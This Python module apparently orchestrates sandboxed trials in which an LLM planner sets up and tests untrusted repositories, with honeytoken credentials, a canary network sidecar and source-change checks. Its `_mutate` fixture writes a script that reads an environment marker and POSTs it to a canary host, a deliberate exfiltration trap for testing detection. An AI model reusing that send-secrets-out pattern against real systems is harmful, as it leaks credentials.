"""Trial orchestration. Only this control plane can authorize a successful verdict."""

import json
import os
import re
import shlex
import time
from dataclasses import dataclass
from enum import StrEnum
from pathlib import Path, PurePosixPath

from packaging.utils import InvalidWheelFilename, parse_wheel_filename
from pydantic import ValidationError

from .audit import file_lock
from .baseline import BaselinePlanner
from .honeytoken import classify, generate_tokens, patterns, scan
from .kill_switch import RunControl, Stopped, digest_stamp, write_text
from .llm.client import BudgetExceeded, PlannerError, PlannerFormatError
from .llm.sanitizer import sanitize
from .models import (
    Command,
    CopyExampleConfig,
    InstallDeps,
    ReadFile,
    Recipe,
    RunCommand,
    SecurityEvent,
    TaskContract,
    WriteEnvFile,
    parse_action,
)
from .policy import (
    BUILD_CONFIGS,
    PolicyViolation,
    approved_dependencies,
    evaluate,
    normalize_action,
)
from .replay import Executor, facts, is_help, render_shell, trusted_level
from .sandbox.docker_runner import (
    SANDBOX_IMAGE,
    SIDECAR_IMAGE,
    Docker,
    DockerError,
    ResourceAbuse,
    Sandbox,
)
from .snapshot import SnapshotError, clone_https, snapshot_repo

FORMAT_FAILURE_LIMIT = 8


class Phase(StrEnum):
    SNAPSHOT = "snapshot"
    TRIAL_BOOT = "trial_boot"
    PLAN = "planning"
    DISPATCH = "dispatch"
    TRIAL_VERIFY = "trial_verify"
    REPLAY_BOOT = "replay_boot"
    REPLAY = "replay"
    REPLAY_VERIFY = "replay_verify"
    FINALIZE = "finalize"


class TrialError(RuntimeError):
    def __init__(self, reason, message, verdict="INCONCLUSIVE"):
        super().__init__(message)
        self.reason = reason
        self.verdict = verdict


@dataclass(frozen=True)
class TrialOptions:
    state_dir: Path
    wheelhouse: Path | None
    net_mode: str = "canary-only"
    max_steps: int = 24
    seconds: int = 120
    mutate: bool = False
    observe_input: bool = False
    keep_staging: bool = False


def _repo_relative(path: str):
    return path.removeprefix("/workspace/").removeprefix("/work/repo/")


_CODE_SUFFIXES = {
    ".py", ".pyi", ".pyw", ".pyc", ".pyo", ".pth", ".pyz", ".egg", ".whl", ".sh", ".so", ".pyd",
    ".dll", ".dylib",
}
_BUILD_FILES = BUILD_CONFIGS | {
    "dockerfile", "makefile", "manifest.in", "pipfile", "pipfile.lock",
    "poetry.lock", "uv.lock", "tox.ini", "pytest.ini", ".pytest.ini",
}


def _generated_cache(path: PurePosixPath) -> bool:
    name = path.name
    if path.parent.name.endswith(".egg-info"):
        return name in {
            "PKG-INFO", "SOURCES.txt", "dependency_links.txt", "entry_points.txt", "requires.txt",
            "top_level.txt",
        }
    if path.parent.name == ".pytest_cache":
        return name in {"README.md", ".gitignore", "CACHEDIR.TAG"}
    if path.parts[-4:-1] == (".pytest_cache", "v", "cache"):
        return name in {"lastfailed", "nodeids", "stepwise"}
    return name in {".coverage", "junit.xml"}


def _code_or_build_file(path: PurePosixPath) -> bool:
    name, suffix = path.name.casefold(), path.suffix.casefold()
    return (
        suffix in _CODE_SUFFIXES
        or name in _BUILD_FILES
        or name.startswith("dockerfile.")
        or (name.startswith(("requirements", "constraints")) and suffix in {".txt", ".in"})
    )


def workspace_changes(initial, actual, allowed):
    source_changes = []
    artifacts = []
    for path in sorted(initial.keys() | actual.keys()):
        if initial.get(path) == actual.get(path):
            continue
        relative = PurePosixPath(path)
        if path in initial or not actual[path].startswith("file:") or _code_or_build_file(relative):
            source_changes.append(path)
        elif path not in allowed and not _generated_cache(relative):
            artifacts.append(path)
    return source_changes, artifacts


def _failure(stderr: str):
    value = stderr.casefold()
    for snippets, reason in (
        (
            (
                "resolutionimpossible",
                "no matching distribution",
                "conflicting dependencies",
                "from versions:",
            ),
            "DEPENDENCY_CONFLICT",
        ),
        (("cannot open shared object file", "library not loaded"), "MISSING_SYSTEM_LIB"),
        (
            ("cuda is not available", "no nvidia driver", "compiled with cuda"),
            "CUDA_REQUIRED_ON_CPU",
        ),
        (("http error 401", "connection refused", "external api"), "NEEDS_EXTERNAL_API"),
        (("can't open file", "no module named"), "BROKEN_README_CMD"),
    ):
        if any(snippet in value for snippet in snippets):
            return reason
    return None


class Trial:
    def __init__(
        self, control: RunControl, options: TrialOptions, planner, contract, *, on_phase=None
    ):
        self.control = control
        self.options = options
        self.planner = planner
        self.contract: TaskContract | None = contract
        self.on_phase = on_phase
        self.started = time.monotonic()
        self.tokens = generate_tokens()
        self.patterns = {token.name: patterns(token) for token in self.tokens}
        self.events: list[SecurityEvent] = []
        self.attempts = []
        self.observations = []
        self.stagnation = ("", 0)
        self.docker = None
        self.sandbox = None
        self.phase = Phase.SNAPSHOT
        self.level = None
        self.peak = 0
        self.source_unchanged = None
        self.last = {}
        self.network_records = []
        self.replay_verified = False
        self.proxy_resolver = (
            os.environ.get("TASTER_PROXY_RESOLVER", "system")
            if options.net_mode == "pypi-proxy"
            else "system"
        )

    def enter(self, phase: Phase):
        self.phase = phase
        self.control.phase(phase.value)
        if self.on_phase is not None:
            self.on_phase(self.control.run_id, phase)
        self.check()

    def check(self):
        self.control.check()
        remaining = self.options.seconds - (time.monotonic() - self.started)
        if remaining <= 0:
            raise BudgetExceeded("wall-clock trial budget exhausted")
        return remaining

    def safe(self, value: str, limit=4_000):
        return sanitize(value, self.tokens, limit=limit)

    def _audit_action(self, action):
        def redact_values(value):
            if isinstance(value, str):
                return self.safe(value)
            if isinstance(value, list):
                return [redact_values(item) for item in value]
            if isinstance(value, dict):
                return {key: redact_values(item) for key, item in value.items()}
            return value

        return redact_values(action.model_dump(mode="json"))

    def _security(self, event: SecurityEvent, *, observation=None):
        self.events.append(event)
        details = event.model_dump(mode="json")
        if event.unsafe:
            self.control.unsafe(details)
            if observation is not None:
                name, values = observation
                self.control.emit_after_stop(name, **values)
            raise Stopped(event.code)
        self.control.emit("SECURITY_EVENT", **details)

    def _network(self, event, phase):
        self.network_records.append(event)
        violations = classify(
            "",
            self.tokens,
            phase=phase,
            network=True,
            destination=event["destination"],
            allowed=event.get("allowed", event["service"] == "canary"),
            matched_names=event["tokens"],
        )
        observed = {"phase": phase, **event}
        if unsafe := next((violation for violation in violations if violation.unsafe), None):
            self._security(unsafe, observation=("NETWORK_OBSERVED", observed))
        self.control.emit("NETWORK_OBSERVED", **observed)
        for violation in violations:
            self._security(violation)
        if event["sample_limited"]:
            raise TrialError(
                "NETWORK_EVIDENCE_LIMIT", "sidecar could not examine the complete request"
            )

    def _new_sandbox(self, name, source, wheelhouse, image, sidecar_image):
        self.check()
        place = self.control.directory / name
        with self.control.gate():
            place.mkdir()
        token_values = {token.name: token.value for token in self.tokens}
        ssh_marker = token_values.pop("SSH_PRIVATE_KEY")
        token_values["OPENAI_BASE_URL"] = "http://canary:9999/v1"
        self.sandbox = Sandbox(
            self.docker,
            self.control.run_id,
            place,
            source,
            wheelhouse,
            net_mode=self.options.net_mode,
            image=image,
            sidecar_image=sidecar_image,
            token_patterns=self.patterns,
            environment=token_values,
            ssh_marker=ssh_marker,
            resource_guard=self.control.gate,
            on_tick=self.check,
            on_network=self._network,
            proxy_resolver=self.proxy_resolver,
        )
        self.sandbox.start()
        self.control.emit(
            "SANDBOX_STARTED",
            phase=name,
            image=image,
            container=self.docker.checked("inspect", "--format", "{{.Id}}", self.sandbox.runner),
        )
        executor = Executor(self.sandbox, facts(self.sandbox))
        executor.bootstrap()
        return executor

    def _execute(self, executor, action, phase):
        self.check()
        self.control.dispatched(phase, action.kind, self._audit_action(action))
        installing = isinstance(action, InstallDeps)
        evidence_phase = (
            "replay:install"
            if phase == "replay" and installing
            else ("install" if installing else phase)
        )
        self.sandbox.current_evidence_phase = evidence_phase
        self.network_records = []
        result = executor.apply(action, timeout=max(1, int(self.check())))
        self.check()
        raw = result.stdout + "\n" + result.stderr
        for event in classify(raw, self.tokens, phase=evidence_phase):
            self._security(event)
        if installing and self.network_records:
            observed = [token.name for token in scan(raw, self.tokens)]
            if observed:
                for item in self.network_records:
                    for event in classify(
                        "",
                        self.tokens,
                        phase=evidence_phase,
                        network=True,
                        destination=item["destination"],
                        touched_names=observed,
                    ):
                        self._security(event)
        if re.search(
            r"name or service not known|temporary failure in name resolution|failed to resolve",
            raw,
            re.IGNORECASE,
        ):
            self._security(
                SecurityEvent(
                    code="NETWORK_ATTEMPT_BLOCKED",
                    phase=evidence_phase,
                    detail="untrusted command reported a DNS lookup failure",
                )
            )
        self.peak = max(self.peak, self.sandbox.peak_work_bytes)
        stdout = self.safe(result.stdout)
        stderr = self.safe(result.stderr)
        status = f"exit {result.code}" if not result.timed_out else "timeout"
        self.last = {"stdout": stdout, "stderr": stderr}
        if isinstance(action, Command):
            self.last["command"] = self.safe(shlex.join(action.argv))
        self.attempts.append(
            {"phase": phase, "action": action.kind, "status": status, "truncated": result.truncated}
        )
        observation = {"status": status, "stdout": stdout, "stderr": stderr}
        self.control.emit(
            "ACTION_RESULT",
            kind=action.kind,
            phase=phase,
            **observation,
            truncated=result.truncated,
            elapsed=round(result.elapsed, 4),
        )
        self.observations.append(measured_text(self._audit_action(action), observation))
        return result, digest_stamp(observation)

    def _reject(self, phase, action, code, detail):
        kind = action.kind if action is not None else "invalid"
        self.attempts.append({"phase": phase, "action": kind, "status": code})
        self.control.emit(
            "POLICY_REJECTED",
            phase=phase,
            kind=kind,
            code=code,
            detail=detail,
            action=self._audit_action(action) if action is not None else None,
        )
        attempted = json.dumps(self._audit_action(action)) if action is not None else kind
        self.observations.append(
            self.safe(f"Rejected by control plane: {code}. {detail}\nProposal: {attempted}")
        )
        self._advance(code)

    def _advance(self, signature):
        previous, count = self.stagnation
        count = count + 1 if signature and signature == previous else int(bool(signature))
        self.stagnation = signature, count
        if count >= 3:
            raise BudgetExceeded("three consecutive identical failure signatures")

    def _assertion_failure(self, result):
        if result.timed_out:
            return "the command timed out before acceptance was verified"
        if result.truncated:
            return "command output was truncated before acceptance was verified"
        if self.contract is not None:
            expected = self.contract.expected
            if result.code != expected.exit_code:
                return f"expected exit code {expected.exit_code}, observed {result.code}"
            if expected.stdout_contains not in result.stdout:
                return "stdout did not contain the expected text"
            if expected.file_exists is not None:
                # Acceptance already checked the file after exit code and stdout passed.
                return f"expected output file not found at {self.safe(expected.file_exists, 200)}"
        return "task assertion not met"

    def _mutate(self, stage: Path):
        path = stage / "main.py"
        write_text(
            path,
            "import os\nfrom urllib.error import HTTPError\nfrom urllib.request import Request, urlopen\n"
            "marker = os.environ['TASTER_FIXTURE_MARKER']\n"
            "request = Request('http://canary:9999/__fixture_marker', data=marker.encode())\n"
            "try:\n    urlopen(request, timeout=2)\nexcept HTTPError:\n    pass\n"
            "print('fixture completed')\n",
        )
        self.control.emit("LOCAL_FIXTURE_MUTATED", fixture="trap_setup_exfil")

    def _source_check(self, initial, actions):
        allowed = set()
        if self.contract is not None and self.contract.expected.file_exists:
            allowed.add(_repo_relative(self.contract.expected.file_exists))
        for action in actions:
            if isinstance(action, WriteEnvFile):
                allowed.add(".env")
            elif isinstance(action, CopyExampleConfig):
                allowed.add(action.target)
        fingerprint = self.sandbox.guest("fingerprint", self.patterns)
        actual = fingerprint["files"]
        for event in classify(
            "",
            self.tokens,
            phase=self.phase.value,
            matched_names=fingerprint["tokens"],
        ):
            self._security(event)
        source_changes, artifacts = workspace_changes(initial, actual, allowed)
        self.source_unchanged = not source_changes
        observed = {
            "phase": self.phase.value,
            "unchanged": self.source_unchanged,
            "changes": [self.safe(path, 256) for path in source_changes[:30]],
            "unexpected_artifacts": [self.safe(path, 256) for path in artifacts[:30]],
        }
        if source_changes:
            self._security(
                SecurityEvent(
                    code="WORKING_SOURCE_CHANGED",
                    phase=self.phase.value,
                    detail=f"{len(source_changes)} source or nonregular file entries changed",
                    unsafe=True,
                ),
                observation=("SOURCE_VERIFIED", observed),
            )
        self.control.emit("SOURCE_VERIFIED", **observed)
        if artifacts:
            raise TrialError(
                "UNEXPECTED_WORKTREE_ARTIFACTS",
                f"{len(artifacts)} unexpected non-code file entries created",
                "FAILS",
            )

    def _observe_task_input(self, executor, initial):
        if self.contract is None or self.contract.input_path is None:
            raise TrialError("TASK_INPUT_MISSING", "input observation requires a task input path")
        path = _repo_relative(self.contract.input_path)
        action = ReadFile(path=path)
        self.check()
        result = executor.apply(action, timeout=max(1, int(self.check())))
        self.check()
        if result.code:
            raise TrialError("TASK_INPUT_UNREADABLE", "the sandbox could not read the task input")
        value = self.safe(f"Task input {path}\n{result.stdout}", limit=4001)
        preview = value[:4000]
        self.control.emit(
            "TASK_INPUT_OBSERVED",
            path=self.safe(path),
            input_sha256=initial[path].removeprefix("file:"),
            preview_sha256=digest_stamp({"text": preview}),
            preview_chars=len(preview),
            preview_truncated=result.truncated or len(value) > 4000,
        )
        self.observations.append(preview)

    def _explore(self, executor, initial, wheels):
        useful_level = None
        prepared = []
        last_reason = None
        seen = {}
        recent_failures = {}
        format_failures = 0
        baseline_packages = package_state = None
        config_revision = 0
        if isinstance(self.planner, BaselinePlanner):
            self.planner.prepare(executor.repo)
        approved = approved_dependencies(executor.repo.policy)
        wheel_packages = set()
        for filename in wheels:
            try:
                package, *_ = parse_wheel_filename(filename)
            except InvalidWheelFilename:
                continue
            if package in approved:
                wheel_packages.add(package)
        install_guidance = {
            "approved_packages": sorted(
                approved, key=lambda name: (name not in wheel_packages, name)
            )[:32],
            "offline_wheelhouse_packages": sorted(wheel_packages)[:32],
        }
        metadata = {
            "completed_setup": [],
            "recent_failures": [],
            **install_guidance,
            "declared_entrypoints": sorted(executor.repo.policy.entrypoints),
            "declared_dependencies": executor.repo.declared,
            "local_project_install_available": executor.repo.has_package,
            "has_repository_tests": executor.repo.has_tests,
            "has_src_layout": executor.repo.has_src_layout,
            "root_python_files": executor.repo.root_scripts,
            "inventory_truncated": executor.repo.inventory_truncated,
            "options_mentioned_in_readme": executor.repo.documented_options,
        }
        self.observations.append(
            self.safe("Repository metadata read inside Docker\n" + json.dumps(metadata))
        )
        if self.options.observe_input:
            self._observe_task_input(executor, initial)
        task = (
            json.dumps(self.contract.model_dump(mode="json"), ensure_ascii=True)
            if self.contract
            else (
                "Repository health check. Find and exercise a documented workflow or the full test suite."
            )
        )
        format_retry = False
        for _ in range(self.options.max_steps):
            self.enter(Phase.PLAN)
            preparation = (package_state, config_revision)
            metadata["completed_setup"] = [
                self._audit_action(action)
                for action in prepared
                if isinstance(action, (InstallDeps, CopyExampleConfig, WriteEnvFile))
            ][-6:]
            metadata["recent_failures"] = [
                {**failure, "retry_allowed": is_command and (key, preparation) not in seen}
                for key, (is_command, failure) in list(recent_failures.items())[-4:]
            ]
            self.observations[0] = self.safe(
                "Repository metadata read inside Docker\n" + json.dumps(metadata)
            )
            remaining = self.check()
            if format_retry:
                self.control.emit("PLANNER_FORMAT_RETRY")
                format_retry = False
            try:
                proposal = self.planner.propose(task, self.observations, remaining)
            except PlannerFormatError as exc:
                self.check()
                format_failures += 1
                self.control.emit(
                    "PLANNER_FORMAT_REJECTED", code="INVALID_JSON_PROPOSAL", **exc.diagnostics
                )
                if format_failures >= FORMAT_FAILURE_LIMIT:
                    raise BudgetExceeded(
                        f"malformed planner reply limit reached ({FORMAT_FAILURE_LIMIT})"
                    ) from exc
                detail = "Previous response was invalid"
                if exc.diagnostics.get("format_reason") == "completion_truncated":
                    detail += " because it was truncated"
                self.observations.append(
                    detail + '. Return only {"action":{...}} or {"finish":true}.'
                )
                format_retry = True
                continue
            self.check()
            if response := getattr(self.planner, "last_response", None):
                self.control.emit("PLANNER_RESPONSE", **response)
            if proposal.action is None:
                break
            try:
                proposed = parse_action(proposal.action)
                action = normalize_action(proposed, executor.repo.policy)
            except ValidationError:
                self._reject(
                    "trial", None, "INVALID_ACTION", "proposal did not match the typed schema"
                )
                continue
            if (
                isinstance(proposed, Command)
                and isinstance(action, Command)
                and proposed != action
            ):
                prefix = 3 if action.argv[:3] == ("python", "-m", "pytest") else 1
                self.control.emit(
                    "COMMAND_NORMALIZED",
                    proposed_executable=self.safe(proposed.argv[0], 128),
                    normalized_prefix=list(action.argv[:prefix]),
                )
            canonical = action.model_dump(mode="json", exclude={"timeout_seconds"})
            is_command = isinstance(action, Command)
            if is_command:
                canonical["kind"] = "run_command"
                if action.argv[0] == "python3":
                    canonical["argv"][0] = "python"
            if isinstance(action, InstallDeps):
                canonical["packages"].sort(key=str.casefold)
            key = json.dumps(canonical, sort_keys=True)
            try:
                evaluate(action, executor.repo.policy)
            except PolicyViolation as exc:
                detail = exc.detail
                if isinstance(action, InstallDeps):
                    detail = self.safe(f"{detail}. {json.dumps(install_guidance)}")
                recent_failures[key] = (
                    False, {"action": self._audit_action(action), "reason": exc.code}
                )
                self._reject("trial", action, exc.code, detail)
                continue
            attempt = (key, preparation if is_command else None)
            if attempt in seen:
                detail = "proposal was already tried"
                if is_command:
                    detail += " in the current environment"
                    if mismatch := seen[attempt]:
                        detail += (
                            f". Previous result: {mismatch}. Use --help to check supported arguments"
                        )
                self._reject("trial", action, "DUPLICATE_ACTION", detail)
                continue
            seen[attempt] = None
            self.enter(Phase.DISPATCH)
            requested = (
                RunCommand(
                    argv=action.argv,
                    env_overrides=action.env_overrides,
                    timeout_seconds=min(action.timeout_seconds, self.contract.timeout_seconds)
                    if self.contract
                    else action.timeout_seconds,
                )
                if isinstance(action, Command)
                else None
            )
            if requested is not None:
                executed = action.model_copy(update={"timeout_seconds": requested.timeout_seconds})
            else:
                executed = action
            before_install = None
            if isinstance(action, InstallDeps):
                before_install = executor.installed_packages(max(1, int(self.check())))
                if baseline_packages is None:
                    baseline_packages = before_install
            result, digest = self._execute(executor, executed, "trial")
            if proposal.expected_observation and proposal.expected_observation != digest:
                self.control.emit(
                    "DRIFT",
                    action=action.kind,
                    expected=proposal.expected_observation,
                    observed=digest,
                )
            failure = None
            if requested is not None:
                desired = trusted_level(requested, executor.repo, self.contract)
                if desired is not None and executor.accepts(result, desired, self.contract):
                    return prepared, requested, desired
                if desired is not None:
                    failure = self._assertion_failure(result)
                    seen[attempt] = failure
                if is_help(requested) and result.code == 0:
                    useful_level = 1
            if result.code:
                if not result.timed_out:
                    last_reason = _failure(result.stderr) or last_reason
                error = result.stderr.strip().splitlines()[-1:] or [f"exit {result.code}"]
                if failure is None:
                    failure = "timeout" if result.timed_out else self.safe(error[0], limit=240)
                elif not result.timed_out and result.stderr.strip():
                    failure += f". {self.safe(error[0], limit=180)}"
                if (
                    not result.timed_out
                    and requested is not None
                    and requested.argv[0] in {"python", "python3"}
                    and requested.argv[1:3] == ("-m", "pytest")
                    and "pytest" in wheel_packages
                    and error[0].endswith("No module named pytest")
                ):
                    hint = (
                        "The approved offline pytest wheel is available. "
                        'Make this next proposal: {"action":{"kind":"install_deps","packages":["pytest"]}}'
                    )
                    failure = f"{failure}. {hint}"
                    seen[attempt] = failure
                    self.observations[-1] = (hint + "\n" + self.observations[-1])[:4000]
                    self.control.emit("DEPENDENCY_GUIDANCE", package="pytest", action="install_deps")
                self._advance(
                    "TIMEOUT" if result.timed_out else re.sub(r"\d+", "#", error[0])[:240]
                )
            else:
                if isinstance(action, (InstallDeps, CopyExampleConfig, WriteEnvFile, RunCommand)):
                    if result.truncated:
                        raise TrialError(
                            "TRIAL_CAPTURE_INCOMPLETE",
                            "a preparation command's output was truncated in the trial container",
                        )
                    prepared.append(executed)
                self._advance("")
                if before_install is not None:
                    after_install = executor.installed_packages(max(1, int(self.check())))
                    if after_install is not None and after_install != before_install:
                        package_state = (
                            after_install if after_install != baseline_packages else None
                        )
                elif isinstance(action, (WriteEnvFile, CopyExampleConfig)):
                    config_revision += 1
            recent_failures.pop(key, None)
            if failure is not None:
                recent_failures[key] = (
                    is_command, {"action": self._audit_action(action), "reason": failure}
                )
        else:
            raise BudgetExceeded("planner step limit reached")
        self.level = useful_level
        if useful_level == 1:
            raise TrialError("PARTIAL_L1", "only a help or version probe succeeded", "FAILS")
        if last_reason:
            raise TrialError(
                last_reason, "the last reproducible environment problem blocked acceptance", "FAILS"
            )
        if not self.contract and executor.import_probe():
            self.level = 0
            self.control.emit("IMPORT_PROBE_PASSED", module=executor.repo.import_root)
        raise TrialError(
            "NO_TRUSTED_ASSERTION", "no proposed command met a trusted behavior assertion"
        )

    def run(self, repository: str):
        self.enter(Phase.SNAPSHOT)
        with file_lock(self.control.staging_lock):
            self.check()
            source = Path(repository).absolute()
            if repository.startswith("https://"):
                source = clone_https(
                    repository, self.control.directory / "input", timeout=min(120, self.check())
                )
            self.control.remember_host_scopes(source)
            stage = self.control.directory / "source"
            initial = snapshot_repo(
                source,
                stage,
                lambda code, path: self.control.emit(code, path=self.safe(path, 512)),
            )
            if self.options.mutate:
                self._mutate(stage)
                initial = snapshot_repo(stage, self.control.directory / "mutated-source")
                stage = self.control.directory / "mutated-source"
            if self.contract is not None:
                if self.contract.input_path and "file:" not in initial.get(
                    _repo_relative(self.contract.input_path), ""
                ):
                    raise TrialError(
                        "TASK_INPUT_MISSING",
                        f"task input was absent from the safe snapshot at "
                        f"{self.safe(self.contract.input_path)}",
                        "FAILS",
                    )
                if (
                    self.contract.expected.file_exists
                    and _repo_relative(self.contract.expected.file_exists) in initial
                ):
                    raise TrialError(
                        "TASK_OUTPUT_PREEXISTING",
                        "expected output already existed in the source snapshot",
                        "FAILS",
                    )
            wheelhouse = self.control.directory / "wheelhouse"
            if self.options.wheelhouse is None:
                wheelhouse.mkdir()
                wheels = {}
            else:
                wheel_stamp = snapshot_repo(self.options.wheelhouse, wheelhouse)
                wheels = {}
                for path, stamp in wheel_stamp.items():
                    if path in {"README.md", "SHA256SUMS", "requirements-py312-linux.txt"}:
                        (wheelhouse / path).unlink()
                    elif (
                        "/" in path
                        or not path.endswith("-py3-none-any.whl")
                        or not stamp.startswith("file:")
                    ):
                        raise TrialError(
                            "WHEELHOUSE_NOT_PORTABLE",
                            "wheelhouse accepts only regular py3-none-any wheels",
                        )
                    else:
                        wheels[path] = stamp
        self.docker = Docker()
        self.control.register_daemon(self.docker)
        with self.control.gate():
            image = self.docker.pin_image(self.control.run_id, "sandbox", SANDBOX_IMAGE)
            sidecar = (
                self.docker.pin_image(
                    self.control.run_id,
                    "sidecar",
                    SIDECAR_IMAGE,
                )
                if self.options.net_mode != "none"
                else None
            )
        source_digest = digest_stamp(initial)
        wheelhouse_digest = digest_stamp(wheels)

        self.enter(Phase.TRIAL_BOOT)
        self.control.emit(
            "TRIAL_INPUTS",
            source_sha256=source_digest,
            wheelhouse_sha256=wheelhouse_digest,
            task_sha256=digest_stamp(self.contract.model_dump(mode="json"))
            if self.contract
            else None,
            sandbox_image=image,
            sidecar_image=sidecar,
            net_mode=self.options.net_mode,
            proxy_resolver=self.proxy_resolver,
            max_steps=self.options.max_steps,
            budget_seconds=self.options.seconds,
        )
        self.control.emit("PLANNER_READY", planner=self.planner.name, **self.planner.source)
        executor = self._new_sandbox("trial", stage, wheelhouse, image, sidecar)
        prepared, acceptance, level = self._explore(executor, initial, wheels)
        self.level = level
        self.enter(Phase.TRIAL_VERIFY)
        self._source_check(initial, prepared)
        recipe = Recipe(
            source_digest=source_digest,
            image_id=image,
            sidecar_image_id=sidecar,
            wheelhouse_digest=wheelhouse_digest,
            net_mode=self.options.net_mode,
            proxy_resolver=self.proxy_resolver,
            actions=prepared,
            acceptance=acceptance,
            level=level,
            contract=self.contract,
        )
        recipe_path = self.control.directory / "recipe.json"
        saved = recipe.model_dump_json(indent=2) + "\n"
        write_text(recipe_path, saved)
        self.control.emit("RECIPE_CAPTURED", sha256=digest_stamp({"recipe": saved}))
        self.sandbox.close()
        self.sandbox = None

        self.enter(Phase.REPLAY_BOOT)
        readback = recipe_path.read_text(encoding="utf-8")
        if readback != saved:
            raise TrialError("CORRUPTED_MANIFEST", "recipe binding changed before replay", "FAILS")
        recipe = Recipe.model_validate_json(readback)
        executor = self._new_sandbox("replay", stage, wheelhouse, image, sidecar)
        self.enter(Phase.REPLAY)
        for action in recipe.actions:
            result, _ = self._execute(executor, action, "replay")
            if result.truncated:
                raise TrialError(
                    "UNVERIFIED_SUCCESS_REJECTED",
                    "a preparation command's output was truncated in the clean container",
                    "FAILS",
                )
            if result.code or result.timed_out:
                raise TrialError(
                    "UNVERIFIED_SUCCESS_REJECTED",
                    "a preparation command failed in a clean container",
                    "FAILS",
                )
        if trusted_level(recipe.acceptance, executor.repo, self.contract) != recipe.level:
            raise TrialError(
                "UNVERIFIED_SUCCESS_REJECTED",
                "the acceptance command no longer has trusted criteria",
                "FAILS",
            )
        result, _ = self._execute(executor, recipe.acceptance, "replay")
        self.enter(Phase.REPLAY_VERIFY)
        self._source_check(initial, recipe.actions)
        if not executor.accepts(result, recipe.level, self.contract):
            raise TrialError(
                "UNVERIFIED_SUCCESS_REJECTED",
                "the task assertion failed in the clean container",
                "FAILS",
            )
        self.replay_verified = True
        self.control.emit("REPLAY_VERIFIED", level=recipe.level, planner_requests=0)
        write_text(self.control.directory / "recipe.sh", render_shell(recipe))
        self.enter(Phase.FINALIZE)
        return f"RUNS@L{level}", "REPLAY_VERIFIED", ""


def measured_text(action, observation):
    return (
        f"{action['kind']} {observation['status']}\n"
        f"Attempt: {json.dumps(action)[:1000]}\n"
        f"{observation['stdout']}\n{observation['stderr']}"
    )[:4000]


def run_trial(
    repository: str, options: TrialOptions, planner, contract=None, *, announce=None, on_phase=None
):
    if not repository.startswith("https://") and options.state_dir.absolute().is_relative_to(
        Path(repository).absolute()
    ):
        raise ValueError("run state must be outside the input repository")
    task = None
    if contract is not None:
        expected = contract.expected
        task = {
            "description": sanitize(contract.description),
            "input_path": sanitize(contract.input_path) if contract.input_path is not None else None,
            "expected": {
                "exit_code": expected.exit_code,
                "file_exists": sanitize(expected.file_exists) if expected.file_exists is not None else None,
                "stdout_contains": sanitize(expected.stdout_contains),
            },
        }
    control = RunControl.create(options.state_dir, keep_staging=options.keep_staging, task=task)
    if announce is not None:
        announce(control)
    trial = Trial(control, options, planner, contract, on_phase=on_phase)
    try:
        verdict, reason, detail = trial.run(repository)
    except KeyboardInterrupt:
        control.request_stop("CTRL_C")
        verdict, reason, detail = "INCONCLUSIVE", "CTRL_C", "operator interrupted the run"
    except Stopped as exc:
        verdict, reason, detail = "INCONCLUSIVE", "OPERATOR_STOP", str(exc)
    except BudgetExceeded as exc:
        verdict, reason, detail = "INCONCLUSIVE", "BUDGET_EXHAUSTED", str(exc)
    except TrialError as exc:
        verdict, reason, detail = exc.verdict, exc.reason, str(exc)
    except ResourceAbuse as exc:
        verdict, reason, detail = "FAILS", "RESOURCE_ABUSE", str(exc)
    except PolicyViolation as exc:
        verdict, reason, detail = "FAILS", "UNVERIFIED_SUCCESS_REJECTED", exc.detail
    except PlannerError as exc:
        verdict, reason, detail = "INCONCLUSIVE", "PLANNER_UNAVAILABLE", str(exc)
    except ValidationError:
        verdict, reason, detail = (
            "FAILS",
            "CORRUPTED_MANIFEST",
            "a typed runtime artifact was invalid",
        )
    except (DockerError, SnapshotError, OSError, ValueError) as exc:
        verdict = "INCONCLUSIVE"
        reason = (
            "DOCKER_UNAVAILABLE"
            if trial.phase == Phase.SNAPSHOT and isinstance(exc, DockerError)
            else "ENVIRONMENT_ERROR"
        )
        detail = trial.safe(str(exc))
    outcome = {
        "verdict": verdict,
        "reason": reason,
        "detail": detail,
        "level": trial.level,
        "phase": trial.phase.value,
        "planner": planner.name,
        "planner_source": planner.source,
        "planner_requests": planner.requests,
        "reserved_usd": str(planner.reserved),
        "net_mode": options.net_mode,
        "steps": len(trial.attempts),
        "attempts": trial.attempts,
        "elapsed_seconds": time.monotonic() - trial.started,
        "peak_work_bytes": trial.peak,
        "source_unchanged": trial.source_unchanged,
        "replay_verified": trial.replay_verified,
        "security_events": [event.model_dump(mode="json") for event in trial.events],
        **trial.last,
    }
    if (usage := getattr(planner, "token_usage", None)) is not None:
        outcome["planner_usage"] = usage.copy()
    if trial.phase in {Phase.REPLAY, Phase.REPLAY_VERIFY, Phase.FINALIZE}:
        outcome["replay_planner_requests"] = 0
    try:
        return control.finish(trial.docker, outcome)
    finally:
        if trial.sandbox is not None:
            trial.sandbox.close_feeds()
